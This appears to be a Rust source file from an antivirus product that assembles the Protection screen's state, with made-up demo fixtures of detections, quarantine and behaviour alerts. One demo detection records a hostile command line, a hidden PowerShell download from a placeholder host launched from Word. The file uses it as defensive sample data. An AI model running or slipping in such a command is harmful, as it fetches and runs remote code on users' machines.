//! What the Protection screen shows about the antivirus, in one read-only
//! snapshot (the agent's `av_state` request): settings, engine and lists,
//! the verdict cache, the schedule, scan history, quarantine, recent
//! detections and the last self-test.

use khandaq_time::UtcTimestamp;
use serde::Serialize;

use crate::config::AvConfig;
use crate::ioc::IocSummary;
use crate::quarantine::{Quarantine, QuarantineItem};
use crate::scan::{self, DetectionRecord, HistoryEntry};
use crate::schedule::{self, ScheduleState};
use crate::selftest::{self, SelfTestResult};

#[derive(Debug, Clone, Serialize)]
pub struct EngineState {
    pub rules: usize,
    pub pack: Option<String>,
    pub version: String,
    pub clamd: bool,
    pub iocs: IocSummary,
}

#[derive(Debug, Clone, Serialize)]
pub struct CacheState {
    pub entries: usize,
    pub hits: u64,
    pub misses: u64,
}

#[derive(Debug, Clone, Serialize)]
pub struct ScheduleView {
    #[serde(flatten)]
    pub state: ScheduleState,
    pub next: Option<UtcTimestamp>,
}

#[derive(Debug, Clone, Serialize)]
pub struct AvState {
    pub settings: AvConfig,
    pub engine: Option<EngineState>,
    pub cache: CacheState,
    pub schedule: ScheduleView,
    pub history: Vec<HistoryEntry>,
    pub quarantine: Vec<QuarantineItem>,
    /// `None` when the quarantine could not be read (permissions).
    pub quarantine_error: Option<String>,
    /// Newest first, at most 50.
    pub detections: Vec<DetectionRecord>,
    pub selftest: Option<SelfTestResult>,
    pub defender: bool,
    pub behaviour: BehaviourView,
}

/// Behaviour protection for the Protection screen: whether it runs, its
/// sources, canaries and learning period, and the newest detections.
#[derive(Debug, Clone, Default, Serialize)]
pub struct BehaviourView {
    pub status: crate::behaviour::store::Status,
    /// Newest first, at most 30.
    pub detections: Vec<crate::behaviour::store::Detection>,
}

pub fn behaviour_view() -> BehaviourView {
    let mut detections = crate::behaviour::store::load();
    detections.truncate(30);
    BehaviourView { status: crate::behaviour::store::load_status(), detections }
}

pub fn snapshot() -> AvState {
    let settings = AvConfig::load();
    let engine = crate::engine::shared().ok().map(|e| EngineState {
        rules: e.rule_count(),
        pack: e.pack().map(|p| p.tag.clone()),
        version: format!("{:08x}", e.version()),
        clamd: e.has_clamd(),
        iocs: e.iocs().summary.clone(),
    });
    let cache = {
        let c = crate::cache::shared();
        CacheState { entries: c.len(), hits: c.hits, misses: c.misses }
    };
    let st = schedule::load_state();
    let next = schedule::next_expected(&settings.schedule, st.last_started, UtcTimestamp::now());
    let (quarantine, quarantine_error) = match Quarantine::system().list() {
        Ok(mut q) => {
            q.sort_by_key(|i| std::cmp::Reverse(i.quarantined_at));
            (q, None)
        }
        Err(e) => (Vec::new(), Some(e.to_string())),
    };
    let mut detections = scan::load_detections();
    detections.sort_by_key(|r| std::cmp::Reverse(r.found_at));
    detections.truncate(50);
    AvState {
        settings,
        engine,
        cache,
        schedule: ScheduleView { state: st, next },
        history: scan::load_history().into_iter().take(30).collect(),
        quarantine,
        quarantine_error,
        detections,
        selftest: selftest::last_result(),
        defender: crate::defender::mpcmdrun_present(),
        behaviour: behaviour_view(),
    }
}

/// A made-up state for the app's demo backend and browser preview
/// (`crates/khandaq-app/fixtures/av_state.json`, written by the test below
/// with `KQ_UPDATE_FIXTURES=1`), so the fixture always has this shape.
pub fn demo(now: UtcTimestamp) -> AvState {
    use crate::config::{Exclusion, ExclusionKind};
    use crate::engine::heuristic;
    use crate::rules::Confidence;
    use khandaq_core::Severity;
    let ago = |m: i64| now - khandaq_time::TimeDelta::minutes(m);
    let settings = AvConfig {
        exclusions: vec![Exclusion {
            reason: "Build output of our own tools".into(),
            reason_key: Some(khandaq_core::Message { key: "av.ex.reason_demo".into(), args: Default::default() }),
            added_by: r"DESKTOP-DEMO\example1".into(),
            added_at: Some(ago(60 * 24 * 3)),
            ..Exclusion::new(ExclusionKind::Path, r"C:\Build\out")
        }],
        ..AvConfig::default()
    };
    let entry = |kind: &str, trigger: &str, m: i64, scanned, cached, infected| HistoryEntry {
        kind: kind.into(),
        trigger: trigger.into(),
        started_at: ago(m),
        finished_at: ago(m - 4),
        scanned,
        cached,
        trusted: scanned / 3,
        skipped: 12,
        timed_out: 0,
        infected,
        cancelled: false,
        log: None,
    };
    let mut d = heuristic(
        "KQ_LNK_Hidden_Shell",
        "Shortcut that starts PowerShell with hidden, encoded or download arguments",
        Confidence::Malicious,
        Severity::High,
    );
    d.engine = "yara-x".into();
    let rec = DetectionRecord {
        path: r"C:\Users\example1\Downloads\Invoice_2026.pdf.lnk".into(),
        sha256: "9f2b5c0d7a1e4b3c8d6f0a2e4c6b8d0f1a3c5e7b9d1f3a5c7e9b1d3f5a7c9e1b".into(),
        detection: d,
        found_by: "av.realtime.files".into(),
        found_at: ago(90),
        second_opinion: vec!["Microsoft Defender: threat found".into()],
        second_opinion_keys: vec![khandaq_core::Message { key: "av.opinion.defender_found".into(), args: Default::default() }],
        signer: None,
        handled_by: Some("policy:av-response".into()),
    };
    let q = QuarantineItem {
        id: "20261104-0931-7f3a".into(),
        original_path: r"C:\Users\example1\Downloads\Invoice_2026.pdf.lnk".into(),
        sha256: rec.sha256.clone(),
        size: 2_412,
        rule: Some("KQ_LNK_Hidden_Shell".into()),
        rule_source: Some("Al-Khandaq rules · Al-Khandaq (GPL-3.0-only)".into()),
        detected_by: Some("av.realtime.files".into()),
        quarantined_at: ago(89),
        owner: None,
        mode: None,
    };
    AvState {
        settings,
        engine: Some(EngineState {
            rules: 1_843,
            pack: Some("20250921".into()),
            version: "5c1e0a9b".into(),
            clamd: false,
            iocs: IocSummary {
                cert_sha1: 11_139,
                c2_ips: 5,
                file_sha256: 0,
                sources: vec!["SSL Blacklist: bundled 2026-11-04".into(), "Feodo Tracker: bundled 2026-11-04".into()],
            },
        }),
        cache: CacheState { entries: 48_210, hits: 41_877, misses: 6_333 },
        schedule: ScheduleView {
            state: ScheduleState { last_started: Some(ago(60 * 24 * 2)), last_finished: Some(ago(60 * 24 * 2 - 9)) },
            next: Some(now + khandaq_time::TimeDelta::days(5)),
        },
        history: vec![
            entry("quick", "manual", 30, 9_412, 8_870, 0),
            entry("removable", "usb", 600, 1_204, 0, 0),
            entry("quick", "scheduled", 60 * 24 * 2, 9_380, 2_115, 1),
        ],
        quarantine: vec![q],
        quarantine_error: None,
        detections: vec![rec],
        selftest: Some(SelfTestResult {
            at: ago(60 * 5),
            khandaq: crate::selftest::Verdict::Detected,
            khandaq_on_disk: crate::selftest::Verdict::NotAvailable,
            defender: crate::selftest::Verdict::Detected,
            defender_how: "real-time protection blocked it".into(),
            defender_how_key: Some(crate::selftest::how_key("av.st.how.blocked")),
            cleaned_up: true,
            caught_by: crate::selftest::CaughtBy::Both,
        }),
        defender: true,
        behaviour: demo_behaviour(now),
    }
}

fn demo_behaviour(now: UtcTimestamp) -> BehaviourView {
    use crate::behaviour::canary::{Canary, State as CState};
    use crate::behaviour::store::{Detection, Kind, ProcNode, State, Status};
    let ago = |m: i64| now - khandaq_time::TimeDelta::minutes(m);
    let node = |pid: u32, image: &str, cmd: &str| ProcNode { pid, image: image.into(), cmdline: cmd.into() };
    let canary = |p: &str| Canary { path: p.into(), sha256: "00".repeat(32), state: CState::Ok };
    let ransom = Detection {
        id: "1762300000000-6120".into(),
        at: ago(42),
        kind: Kind::Ransomware,
        title: "Ransomware behaviour: files encrypted".into(),
        level: "critical".into(),
        rule_id: String::new(),
        rule_author: "Al-Khandaq".into(),
        rule_license: "GPL-3.0-only".into(),
        rule_source: "heuristic".into(),
        pid: 6120,
        image: r"C:\Users\example1\Downloads\invoice_2026.exe".into(),
        cmdline: r#""C:\Users\example1\Downloads\invoice_2026.exe""#.into(),
        tree: vec![node(4120, r"C:\Windows\explorer.exe", ""), node(6120, r"C:\Users\example1\Downloads\invoice_2026.exe", "")],
        summary: "rewrote 14 files in a minute, 9 of them now look encrypted, 12 renamed to .locked".into(),
        summary_key: Some(khandaq_core::Message {
            key: "bh.sum.encryption_renamed".into(),
            args: [("n", "14"), ("encrypted", "9"), ("renamed", "12"), ("ext", "locked")]
                .map(|(k, v)| (k.to_string(), v.to_string()))
                .into(),
        }),
        evidence: [("new_extension".to_string(), "locked".to_string()), ("files_encrypted".to_string(), "9".to_string())]
            .into_iter()
            .collect(),
        state: State::Contained,
        suspended: vec![6120],
        started: Default::default(),
        quarantined: Some("20261105-064747-976".into()),
        simulated: false,
        attack: vec!["T1486".into()],
    };
    let office = Detection {
        id: "1762290000000-7712".into(),
        at: ago(60 * 5),
        kind: Kind::Rule,
        title: "Suspicious Microsoft Office Child Process".into(),
        level: "high".into(),
        rule_id: "438025f9-5856-4663-83f7-52f878a70a50".into(),
        rule_author: "Florian Roth (Nextron Systems), Markus Neis, FPT.EagleEye Team, Vadim Khrykov, Cyb3rEng, Michael Haag, Christopher Peacock @securepeacock, @scythe_io".into(),
        rule_license: "DRL-1.1".into(),
        rule_source: "bundled".into(),
        pid: 7712,
        image: r"C:\Windows\System32\cmd.exe".into(),
        cmdline: "cmd.exe /c powershell -w hidden -c iwr http://example.test/a.ps1".into(),
        tree: vec![
            node(4120, r"C:\Windows\explorer.exe", ""),
            node(7100, r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE", "WINWORD.EXE /n invoice.docm"),
            node(7712, r"C:\Windows\System32\cmd.exe", "cmd.exe /c powershell -w hidden -c iwr http://example.test/a.ps1"),
        ],
        summary: "matched the rule \"Suspicious Microsoft Office Child Process\"".into(),
        summary_key: Some(khandaq_core::Message {
            key: "bh.sum.rule".into(),
            args: [("rule".to_string(), "Suspicious Microsoft Office Child Process".to_string())].into(),
        }),
        evidence: Default::default(),
        state: State::Alerted,
        suspended: Vec::new(),
        started: Default::default(),
        quarantined: None,
        simulated: false,
        attack: vec!["T1204.002".into()],
    };
    BehaviourView {
        status: Status {
            running: true,
            sources: vec!["etw:kernel-process".into(), "etw:kernel-file".into(), "etw:dns-client".into(), "etw:kernel-network".into()],
            rules: 17,
            rule_problems: Vec::new(),
            canaries: vec![
                canary(r"C:\Users\example1\Documents\~$khandaq-canary-0.docx"),
                canary(r"C:\Users\example1\Desktop\~$khandaq-canary-0.docx"),
            ],
            learning_until: None,
            events_seen: 48_211,
            started_at: Some(ago(60 * 26)),
            checked_at: Some(ago(1)),
            sysmon: Some("not_installed".into()),
            cpu_percent: 0.23,
            refused_under: None,
        },
        detections: vec![ransom, office],
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn snapshot_and_demo_serialise() {
        let s = serde_json::to_value(snapshot()).unwrap();
        assert!(s["settings"]["schedule"]["every_days"].is_number());
        let d = serde_json::to_string_pretty(&demo(UtcTimestamp::now())).unwrap();
        assert!(d.contains("KQ_LNK_Hidden_Shell"));
        if std::env::var_os("KQ_UPDATE_FIXTURES").is_some() {
            let p = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../khandaq-app/fixtures/av_state.json");
            std::fs::write(p, d + "\n").unwrap();
        }
    }
}
